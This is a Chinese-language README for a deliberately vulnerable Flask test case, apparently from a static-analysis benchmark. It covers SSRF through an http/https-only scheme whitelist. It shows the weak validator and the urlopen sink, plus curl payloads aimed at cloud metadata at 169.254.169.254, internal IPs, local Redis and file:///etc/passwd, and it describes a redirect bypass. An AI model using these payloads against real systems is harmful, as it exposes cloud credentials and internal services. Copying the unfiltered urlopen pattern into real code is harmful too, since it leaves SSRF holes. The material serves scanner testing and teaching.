# SSRF Test Case 04 - urllib Scheme Whitelist Bypass

## 漏洞描述
本测试用例展示了通过 HTTP/HTTPS scheme 白名单无法阻止 SSRF 的漏洞。应用程序仅校验 URL scheme 是否为 `http` 或 `https`，但 `http://169.254.169.254/` 的 scheme 就是 `http`，因此直接通过检查并访问云元数据服务。

## 架构
- **入口点**: `app.py` - Flask API端点
- **控制器**: `routes/feed.py` - 处理 RSS Feed 订阅
- **服务层**: `services/feed.py` - 发起 HTTP 请求 **(SINK点)**
- **模型层**: `models/feed_log.py` - 请求日志
- **工具类**: `utils/scheme_validator.py` - Scheme 白名单验证 **(BYPASS点)**

## 数据流
```
HTTP Request (feed_url parameter)
    ↓
app.py:subscribe_feed() [SOURCE]
    ↓
FeedController.subscribe() [PROPAGATION]
    ↓
SchemeValidator.validate_scheme() [INCOMPLETE DEFENSE - 仅检查scheme]
    ↓
FeedService.fetch_feed() [SINK - SSRF]
    ↓
urllib.request.urlopen(Request(feed_url)) [OUTBOUND REQUEST]
```

## 漏洞点

### 不完整的 Scheme 验证 (`utils/scheme_validator.py:14-30`)

**问题代码**:
```python
ALLOWED_SCHEMES = {'http', 'https'}

parsed = urlparse(url)
scheme = parsed.scheme.lower()

if scheme not in ALLOWED_SCHEMES:
    return False, "URL scheme not allowed"

# WEAKNESS: Does not check if host is internal/private address
```

**绕过逻辑**:
- `http://169.254.169.254/latest/meta-data/` → scheme 为 `http` → 在白名单中 → 通过验证
- `http://10.0.0.1:8080/admin` → scheme 为 `http` → 通过验证
- `http://127.0.0.1:6379/` → scheme 为 `http` → 通过验证

### urllib.request.urlopen SINK (`services/feed.py:22-26`)

```python
req = Request(feed_url)
with urllib.request.urlopen(req, timeout=self.timeout) as response:
    content = response.read(4096).decode('utf-8', errors='replace')
```

**额外绕过**: HTTP 重定向链。若攻击者控制外部服务器，可设置 302 重定向到内网地址，`urlopen` 会自动跟随重定向，scheme 检查已在重定向前完成。

## 与02用例防护方式的区别

| 用例 | 防护机制 | 绕过方式 |
|------|---------|---------|
| 02 (SSRF) | IP 黑名单（127.0.0.1/localhost/169.254.169.254） | 使用其他内网 IP（10.x.x.x, 192.168.x.x） |
| 04 | Scheme 白名单（仅允许 http/https） | `http://169.254.169.254/` scheme 为 http，通过白名单 |

## 攻击示例

```bash
# 访问云元数据服务 (AWS/GCP/Azure)
curl -X POST http://localhost:5013/api/feeds/subscribe \
  -H "Content-Type: application/json" \
  -d '{"feed_url": "http://169.254.169.254/latest/meta-data/"}'

# 访问内网服务
curl -X POST http://localhost:5013/api/feeds/subscribe \
  -H "Content-Type: application/json" \
  -d '{"feed_url": "http://10.0.0.1:8080/"}'

# 访问本地服务
curl -X POST http://localhost:5013/api/feeds/subscribe \
  -H "Content-Type: application/json" \
  -d '{"feed_url": "http://127.0.0.1:6379/"}'

# 访问本地其他端口
curl -X POST http://localhost:5013/api/feeds/subscribe \
  -H "Content-Type: application/json" \
  -d '{"feed_url": "http://localhost:8080/admin"}'

# file:// 被正确拦截（scheme 不在白名单）
curl -X POST http://localhost:5013/api/feeds/subscribe \
  -H "Content-Type: application/json" \
  -d '{"feed_url": "file:///etc/passwd"}'
```

## 测试方法
```bash
# 测试1: 正常 RSS Feed
curl -X POST http://localhost:5013/api/feeds/subscribe \
  -H "Content-Type: application/json" \
  -d '{"feed_url": "https://example.com/feed.xml"}'

# 测试2: file:// 被拦截（防护生效）
curl -X POST http://localhost:5013/api/feeds/subscribe \
  -H "Content-Type: application/json" \
  -d '{"feed_url": "file:///etc/passwd"}'

# 测试3: http:// 绕过访问元数据（防护不足）
curl -X POST http://localhost:5013/api/feeds/subscribe \
  -H "Content-Type: application/json" \
  -d '{"feed_url": "http://169.254.169.254/"}'
```

## 预期检测
静态扫描工具应该检测到:
- `urllib.request.urlopen()` 使用用户控制的 URL
- Scheme 白名单不足以防止 SSRF，需要同时验证目标主机
- 缺少对私有 IP 地址的过滤（RFC 1918, 169.254.x.x, ::1 等）
- `urlopen` 默认跟随 HTTP 重定向，可被重定向绕过
